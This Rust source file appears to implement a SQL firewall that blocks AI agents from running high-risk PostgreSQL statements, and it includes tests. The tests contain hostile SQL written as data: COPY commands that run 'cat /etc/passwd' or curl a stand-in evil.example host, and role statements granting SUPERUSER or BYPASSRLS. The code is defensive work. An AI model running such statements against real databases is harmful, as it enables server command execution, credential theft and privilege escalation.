//! SQL firewall hardening for high-risk PostgreSQL protocol and SQL paths (V2-011).
//!
//! Detects:
//! - `COPY ... FROM/TO PROGRAM` and arbitrary `COPY` file paths (blocked for agents)
//! - Foreign Data Wrapper / Server / User Mapping DDL (`CREATE`/`ALTER FOREIGN DATA WRAPPER`,
//!   `CREATE`/`ALTER SERVER`, `CREATE`/`ALTER USER MAPPING`)
//! - Privilege escalation (`CREATE ROLE ... SUPERUSER/REPLICATION/BYPASSRLS`,
//!   `ALTER ROLE ... SUPERUSER/REPLICATION/BYPASSRLS`, `GRANT <role> TO <grantee>`)
//! - Streaming replication protocol commands (`IDENTIFY_SYSTEM`, `START_REPLICATION`,
//!   `CREATE_REPLICATION_SLOT`, `BASE_BACKUP`) when `is_agent == true`.

use pg_query::protobuf::{node::Node as NodeEnum, DefElem, Node};

/// Enforcement action recommended by SQL firewall hardening.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum HardeningAction {
    /// Block the statement immediately.
    Block,
    /// Hold the statement for human approval.
    Hold,
}

/// Finding produced when a high-risk PostgreSQL SQL or protocol path is detected.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct HardeningFinding {
    /// Recommended action.
    pub action: HardeningAction,
    /// Stable rule identifier for receipts and shadow-mode logs.
    pub rule: &'static str,
    /// Human-readable explanation (never contains row values or secrets).
    pub reason: String,
    /// Uppercase statement kind label for audit receipts.
    pub statement_kind: &'static str,
}

/// Inspect `sql` for high-risk PostgreSQL protocol and SQL paths.
///
/// Returns `Some(HardeningFinding)` for the first matched rule, or `None` if safe.
pub fn inspect_hardened_sql(sql: &str, is_agent: bool) -> Option<HardeningFinding> {
    if is_agent {
        if let Some(cmd) = detect_replication_command(sql) {
            return Some(HardeningFinding {
                action: HardeningAction::Block,
                rule: "replication_protocol_blocked",
                reason: format!(
                    "blocked: replication protocol command '{cmd}' is not permitted for agents"
                ),
                statement_kind: "REPLICATION",
            });
        }
    }

    let parsed = pg_query::parse(sql).ok()?;
    for raw in &parsed.protobuf.stmts {
        let Some(node) = raw.stmt.as_ref().and_then(|s| s.node.as_ref()) else {
            continue;
        };

        if let Some(finding) = inspect_ast_node(node, is_agent) {
            return Some(finding);
        }
    }

    None
}

fn inspect_ast_node(node: &NodeEnum, is_agent: bool) -> Option<HardeningFinding> {
    match node {
        NodeEnum::CopyStmt(copy) if is_agent => {
            if copy.is_program {
                return Some(HardeningFinding {
                    action: HardeningAction::Block,
                    rule: "copy_program_blocked",
                    reason: "blocked: COPY FROM/TO PROGRAM is not permitted for agents".to_string(),
                    statement_kind: "COPY",
                });
            }
            if !copy.filename.is_empty() {
                return Some(HardeningFinding {
                    action: HardeningAction::Block,
                    rule: "copy_file_blocked",
                    reason: "blocked: COPY with server file path is not permitted for agents"
                        .to_string(),
                    statement_kind: "COPY",
                });
            }
            None
        }
        NodeEnum::CreateFdwStmt(_)
        | NodeEnum::AlterFdwStmt(_)
        | NodeEnum::CreateForeignServerStmt(_)
        | NodeEnum::AlterForeignServerStmt(_)
        | NodeEnum::CreateUserMappingStmt(_)
        | NodeEnum::AlterUserMappingStmt(_) => Some(HardeningFinding {
            action: HardeningAction::Block,
            rule: "fdw_ddl_blocked",
            reason: "blocked: Foreign Data Wrapper / Server / User Mapping DDL is not permitted"
                .to_string(),
            statement_kind: "DDL",
        }),
        NodeEnum::CreateRoleStmt(role) => {
            if let Some(priv_name) = find_privileged_role_option(&role.options) {
                return Some(HardeningFinding {
                    action: HardeningAction::Block,
                    rule: "privilege_escalation_blocked",
                    reason: format!(
                        "blocked: CREATE ROLE with {priv_name} privilege is not permitted"
                    ),
                    statement_kind: "ROLE",
                });
            }
            None
        }
        NodeEnum::AlterRoleStmt(role) => {
            if let Some(priv_name) = find_privileged_role_option(&role.options) {
                return Some(HardeningFinding {
                    action: HardeningAction::Block,
                    rule: "privilege_escalation_blocked",
                    reason: format!(
                        "blocked: ALTER ROLE with {priv_name} privilege is not permitted"
                    ),
                    statement_kind: "ROLE",
                });
            }
            None
        }
        NodeEnum::GrantRoleStmt(grant) if grant.is_grant => Some(HardeningFinding {
            action: HardeningAction::Block,
            rule: "privilege_escalation_blocked",
            reason: "blocked: GRANT role membership is not permitted".to_string(),
            statement_kind: "GRANT",
        }),
        _ => None,
    }
}

fn find_privileged_role_option(options: &[Node]) -> Option<&'static str> {
    for opt in options {
        let Some(NodeEnum::DefElem(def)) = &opt.node else {
            continue;
        };
        if !defelem_is_enabled(def) {
            continue;
        }
        match def.defname.to_ascii_lowercase().as_str() {
            "superuser" => return Some("SUPERUSER"),
            "isreplication" | "canreplication" | "replication" => return Some("REPLICATION"),
            "bypassrls" => return Some("BYPASSRLS"),
            _ => {}
        }
    }
    None
}

fn defelem_is_enabled(def: &DefElem) -> bool {
    let Some(arg) = def.arg.as_deref().and_then(|n| n.node.as_ref()) else {
        return true;
    };
    match arg {
        NodeEnum::Integer(i) => i.ival != 0,
        NodeEnum::Boolean(b) => b.boolval,
        _ => true,
    }
}

fn detect_replication_command(sql: &str) -> Option<&'static str> {
    for segment in sql.split(';') {
        let trimmed = strip_leading_ws_and_comments(segment);
        if trimmed.is_empty() {
            continue;
        }
        let kw_end = trimmed
            .find(|c: char| c.is_ascii_whitespace() || c == '(')
            .unwrap_or(trimmed.len());
        let kw = &trimmed[..kw_end];
        if kw.eq_ignore_ascii_case("IDENTIFY_SYSTEM") {
            return Some("IDENTIFY_SYSTEM");
        }
        if kw.eq_ignore_ascii_case("START_REPLICATION") {
            return Some("START_REPLICATION");
        }
        if kw.eq_ignore_ascii_case("CREATE_REPLICATION_SLOT") {
            return Some("CREATE_REPLICATION_SLOT");
        }
        if kw.eq_ignore_ascii_case("BASE_BACKUP") {
            return Some("BASE_BACKUP");
        }
    }
    None
}

fn strip_leading_ws_and_comments(mut s: &str) -> &str {
    loop {
        s = s.trim_start();
        if let Some(rest) = s.strip_prefix("--") {
            match rest.find('\n') {
                Some(idx) => s = &rest[idx + 1..],
                None => return "",
            }
        } else if let Some(rest) = s.strip_prefix("/*") {
            match rest.find("*/") {
                Some(idx) => s = &rest[idx + 2..],
                None => return "",
            }
        } else {
            return s;
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn blocks_copy_program_and_file_paths_for_agents_only() {
        for sql in [
            "COPY users FROM PROGRAM 'cat /etc/passwd';",
            "COPY (SELECT 1) TO PROGRAM 'curl http://evil.example';",
            "COPY users FROM '/etc/passwd';",
            "COPY users TO '/tmp/dump.csv';",
        ] {
            let finding = inspect_hardened_sql(sql, true)
                .unwrap_or_else(|| panic!("expected finding for agent SQL: {sql}"));
            assert_eq!(finding.action, HardeningAction::Block);
            assert!(
                finding.rule == "copy_program_blocked" || finding.rule == "copy_file_blocked",
                "unexpected rule: {}",
                finding.rule
            );
            assert!(
                inspect_hardened_sql(sql, false).is_none(),
                "non-agent COPY should not be blocked by agent rule: {sql}"
            );
        }

        // STDIN / STDOUT streaming COPY is safe for agents.
        assert!(inspect_hardened_sql("COPY users FROM STDIN;", true).is_none());
        assert!(inspect_hardened_sql("COPY (SELECT id FROM users) TO STDOUT;", true).is_none());
    }

    #[test]
    fn blocks_fdw_server_and_user_mapping_ddl() {
        for sql in [
            "CREATE FOREIGN DATA WRAPPER postgres_fdw;",
            "ALTER FOREIGN DATA WRAPPER postgres_fdw NO VALIDATOR;",
            "CREATE SERVER foreign_srv FOREIGN DATA WRAPPER postgres_fdw OPTIONS (host '10.0.0.1');",
            "ALTER SERVER foreign_srv OPTIONS (SET host '10.0.0.2');",
            "CREATE USER MAPPING FOR current_user SERVER foreign_srv OPTIONS (user 'admin');",
            "ALTER USER MAPPING FOR current_user SERVER foreign_srv OPTIONS (SET user 'other');",
        ] {
            let finding = inspect_hardened_sql(sql, true)
                .unwrap_or_else(|| panic!("expected FDW finding for: {sql}"));
            assert_eq!(finding.action, HardeningAction::Block);
            assert_eq!(finding.rule, "fdw_ddl_blocked");
        }
    }

    #[test]
    fn blocks_privilege_escalation_statements() {
        for sql in [
            "ALTER ROLE app_user SUPERUSER;",
            "ALTER ROLE app_user WITH REPLICATION;",
            "ALTER ROLE app_user BYPASSRLS;",
            "CREATE ROLE evil_role SUPERUSER;",
            "CREATE ROLE repl_role REPLICATION;",
            "CREATE ROLE rls_role BYPASSRLS;",
            "GRANT postgres TO app_user;",
            "GRANT pg_read_all_data TO app_user WITH ADMIN OPTION;",
        ] {
            let finding = inspect_hardened_sql(sql, true)
                .unwrap_or_else(|| panic!("expected priv-esc finding for: {sql}"));
            assert_eq!(finding.action, HardeningAction::Block);
            assert_eq!(finding.rule, "privilege_escalation_blocked");
        }

        // Non-privileged role operations and table grants are not blocked by this rule.
        assert!(inspect_hardened_sql("CREATE ROLE readonly_user LOGIN;", true).is_none());
        assert!(inspect_hardened_sql("ALTER ROLE app_user NOSUPERUSER;", true).is_none());
        assert!(
            inspect_hardened_sql("ALTER ROLE app_user NOREPLICATION NOBYPASSRLS;", true).is_none()
        );
        assert!(inspect_hardened_sql("GRANT SELECT ON orders TO readonly_user;", true).is_none());
    }

    #[test]
    fn blocks_replication_protocol_commands_for_agents() {
        for sql in [
            "IDENTIFY_SYSTEM",
            "  identify_system ;",
            "-- comment\nSTART_REPLICATION SLOT my_slot LOGICAL 0/0",
            "/* block */ CREATE_REPLICATION_SLOT my_slot LOGICAL pgoutput",
            "BASE_BACKUP (LABEL 'backup', PROGRESS)",
            "SELECT 1; START_REPLICATION 0/1000000",
        ] {
            let finding = inspect_hardened_sql(sql, true)
                .unwrap_or_else(|| panic!("expected replication finding for: {sql}"));
            assert_eq!(finding.action, HardeningAction::Block);
            assert_eq!(finding.rule, "replication_protocol_blocked");
            assert!(
                inspect_hardened_sql(sql, false).is_none(),
                "non-agent replication command should not be blocked: {sql}"
            );
        }
    }

    #[test]
    fn allows_normal_sql_statements() {
        for sql in [
            "SELECT * FROM customers WHERE id = 1;",
            "INSERT INTO orders (id) VALUES (1);",
            "UPDATE users SET name = 'a' WHERE id = 1;",
            "DELETE FROM sessions WHERE expired_at < now();",
        ] {
            assert!(inspect_hardened_sql(sql, true).is_none(), "sql: {sql}");
        }
    }
}
